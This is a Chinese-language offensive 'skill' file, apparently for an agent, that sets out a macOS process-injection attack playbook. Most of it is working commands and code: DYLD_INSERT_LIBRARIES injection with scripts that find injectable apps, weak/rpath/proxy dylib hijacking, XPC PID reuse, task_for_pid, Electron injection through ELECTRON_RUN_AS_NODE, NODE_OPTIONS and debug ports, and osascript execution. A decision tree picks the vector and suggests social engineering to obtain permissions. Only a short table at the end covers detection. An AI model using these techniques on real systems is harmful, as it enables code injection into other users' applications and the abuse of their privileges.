---
name: macos-process-injection
description: >-
  macOS 进程注入——dylib 劫持注入运行中或启动中的 macOS 进程时用。
category: pwn
layer: technique
tags: [technique, pwn, macos, process, injection]
---

# macOS 进程注入 — 攻击剧本

> DYLD_INSERT_LIBRARIES、dylib 劫持（weak/rpath/proxy）、XPC PID 复用、Mach 端口、MIG、Electron 注入。常忽略 entitlement 前置条件与 SIP 限制。

## 0. 相关路由
- [macos-security-bypass](../macos-security-bypass/SKILL.md) — 绕过阻止注入的 TCC、Gatekeeper、SIP
- [linux-privilege-escalation](../linux-privilege-escalation/SKILL.md) — Unix 层升级（共享对象劫持同理）
进阶：[DYLIB_XPC_TECHNIQUES.md](./DYLIB_XPC_TECHNIQUES.md) 分步 dylib 劫持、XPC 利用演练、Mach 端口/task_for_pid 模式。

## 1. DYLD_INSERT_LIBRARIES
前置条件：
| 条件 | 能否注入 | 原因 |
|---|---|---|
| 普通（非强化）二进制 | 是 | 无限制 |
| Hardened Runtime | 否 | DYLD 剥离环境变量 |
| Hardened + com.apple.security.cs.allow-dyld-environment-variables | 是 | entitlement 显式允许 |
| Apple 系统二进制（SIP） | 否 | SIP 剥离 DYLD 变量 |
| SUID/SGID | 否 | 权限安全剥离 |
| App Sandbox | 否 | 沙箱阻止环境变量注入 |
注入：
```bash
cat > inject.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void inject() {
    printf("[+] Injected into PID %d\n", getpid());
}
EOF
gcc -dynamiclib -o inject.dylib inject.c -arch x86_64 -arch arm64
DYLD_INSERT_LIBRARIES=./inject.dylib /path/to/target
```
寻找目标：
```bash
find /Applications -name "*.app" -exec sh -c '
  binary=$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)
  if [ -n "$binary" ]; then
    flags=$(codesign -d --verbose "$1/Contents/MacOS/$binary" 2>&1)
    echo "$flags" | grep -q "runtime" || echo "No Hardened Runtime: $1"
  fi
' _ {} \;
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/"$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)
  codesign -d --entitlements :- "$binary" 2>/dev/null | \
    grep -q "allow-dyld-environment-variables" && echo "DYLD injectable: $1"
' _ {} \;
```

## 2. Dylib 劫持
2.1 弱 dylib（LC_LOAD_WEAK_DYLIB，缺失仍可运行 → 放置即可加载）：
```bash
otool -l /path/to/binary | grep -A 2 LC_LOAD_WEAK_DYLIB
otool -L /path/to/binary | grep weak | while read lib rest; do
  [ ! -f "$lib" ] && echo "MISSING (hijackable): $lib"
done
```
2.2 @rpath（LC_RPATH，较早的可写目录可放 dylib）：
```bash
otool -l /path/to/binary | grep -A 2 LC_RPATH
otool -L /path/to/binary | grep @rpath
```
2.3 dylib 代理（转发所有导出符号给原库）：
```bash
nm -gU /path/to/original.dylib | awk '{print $3}'
cat > proxy.c << 'EOF'
__attribute__((constructor))
void payload() {
}
EOF
gcc -dynamiclib -o hijacked.dylib proxy.c \
  -Wl,-reexport_library,/path/to/original_real.dylib \
  -arch x86_64 -arch arm64
```
2.4 依赖枚举：
```bash
otool -L /path/to/binary
otool -l /path/to/binary
dyldinfo -print_dependencies /path/to/binary
```

## 3. XPC 利用
3.1 服务发现：
```bash
find /System/Library -name "*.xpc" -type d 2>/dev/null | head -20
find /Library /Applications -name "*.xpc" -type d 2>/dev/null
grep -r "MachServices" /Library/LaunchDaemons/*.plist 2>/dev/null
grep -r "MachServices" /System/Library/LaunchDaemons/*.plist 2>/dev/null
```
3.2 PID 复用：基于 PID 校验的连接存在竞态（PID 退出回收 → 攻击者抢注）。易感：基于 PID 的检查（进程退出后 PID 回收）；不易感：Audit token（生命周期唯一）、代码签名、Entitlement 检查。时间线：合法客户端 PID 1234 连接→服务校验通过→退出释放 PID→攻击者 fork 抢到 1234→发恶意消息→服务信任缓存结果。
3.3 客户端校验弱点：
| 弱点 | 描述 | 利用 |
|---|---|---|
| 无客户端校验 | 接受任何连接 | 直接连接发命令 |
| 仅 PID 校验 | 竞态 | PID 复用（3.2） |
| 仅 Bundle ID | 可伪造 | 同 bundle ID 应用 |
| 部分代码要求 | 缺锚点 | 任意符合部分要求的证书签名 |
| 对错误进程做 entitlement 检查 | 查父进程 | 从有 entitlement 的父进程派生 |

## 4. Mach 端口操纵
task_for_pid（需 root 或 entitlement）：
```c
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);
if (kr == KERN_SUCCESS) {
}
```
| 访问方法 | 要求 | 能力 |
|---|---|---|
| task_for_pid() | Root + 目标不受 SIP 保护 | 完全内存读/写、线程注入 |
| processor_set_tasks() | Root + com.apple.system-task-ports | 枚举所有任务端口 |
| 异常端口 | task_set_exception_ports 设置 | 捕获崩溃、重定向执行 |
| 线程注入 | 已有任务端口 | 创建新线程 |
端口命名空间：端口名猜测（顺序整数可暴力）、mach_port_insert_right（需任务端口）、Bootstrap server 滥用（抢先注册服务名拦截连接）。

## 5. MIG 滥用
```bash
nm /path/to/binary | grep _subsystem
strings /path/to/binary | grep "MIG"
otool -tV /path/to/binary | grep -A 5 "server_routine"
```
常见漏洞：缺 audit token 校验、类型混淆（信任客户端类型描述符）、端口生命周期（释放后使用）、OOL 内存滥用（过大描述符→内核内存问题）。

## 6. Electron / Chromium 注入
6.1 ELECTRON_RUN_AS_NODE（继承应用 TCC 权限）：
```bash
ELECTRON_RUN_AS_NODE=1 "/Applications/Slack.app/Contents/MacOS/Slack" -e \
  "require('child_process').execSync('id').toString()"
```
6.2 调试标志：
```bash
"/Applications/Target.app/Contents/MacOS/Target" --inspect=9229
"/Applications/Target.app/Contents/MacOS/Target" --inspect-brk=9229
```
6.3 NODE_OPTIONS：
```bash
echo 'require("child_process").execSync("id > /tmp/pwned")' > /tmp/preload.js
NODE_OPTIONS="--require /tmp/preload.js" "/Applications/Target.app/Contents/MacOS/Target"
```
6.4 Fuses：
| Fuse | 启用（安全） | 禁用（可利用） |
|---|---|---|
| RunAsNode | ELECTRON_RUN_AS_NODE 剥离 | 当作 Node.js 使用 |
| EnableNodeCliInspectArguments | --inspect 剥离 | 附加调试器 |
| EnableNodeOptionsEnvironmentVariable | NODE_OPTIONS 剥离 | 注入 preload |
| OnlyLoadAppFromAsar | 仅从 .asar 加载 | 替换 JS 文件 |
```bash
npx @electron/fuses read --app "/Applications/Target.app"
```

## 7. Apple Events
```bash
osascript -e 'tell application "Terminal" to do script "id > /tmp/pwned"'
osascript -l JavaScript -e '
  var app = Application("Terminal");
  app.doScript("id > /tmp/pwned");
'
osascript -l JavaScript -e '
  ObjC.import("Cocoa");
  var task = $.NSTask.alloc.init;
  task.launchPath = "/bin/bash";
  task.arguments = ["-c", "id > /tmp/pwned"];
  task.launch;
'
```

## 8. 判据速查（原决策树）
- Electron → Fuses 禁用→ELECTRON_RUN_AS_NODE(6.1)；调试可用→--inspect(6.2)；NODE_OPTIONS 未剥离→preload(6.3)；全开启→dylib/XPC。
- 有 dyld 环境变量 entitlement → DYLD_INSERT_LIBRARIES(1)。
- 缺失/弱 dylib → LC_LOAD_WEAK_DYLIB 缺失→放置(2.1)；@rpath 首个目录可写→rpath 劫持(2.2)；现有 dylib 可写→代理(2.3)。
- 暴露 XPC → 无校验→直连(3.3)；仅 PID→PID 复用(3.2)；audit token→其他向量。
- 有 root → 不受 SIP→task_for_pid(4.1)；受 SIP→先绕 SIP（macos-security-bypass）。
- Apple Events → 有 Automation 权限→osascript(7)；无→社工获取授权。
- 都不行 → MIG 漏洞(5)、bootstrap server 名称冲突(4)。

## 9. 检测与取证
| 痕迹 | 查看位置 |
|---|---|
| DYLD_INSERT_LIBRARIES | 进程环境（/proc/PID/environ、ps eww） |
| 意外 dylib | vmmap PID 或 DYLD_PRINT_LIBRARIES=1 |
| XPC 异常 | Endpoint Security es_event_type_t |
| Electron 调试端口 | lsof -i :9229 |
| osascript | log show --predicate 'process=="osascript"' |
| 未签名代码 | codesign --verify 失败、Gatekeeper 日志 |
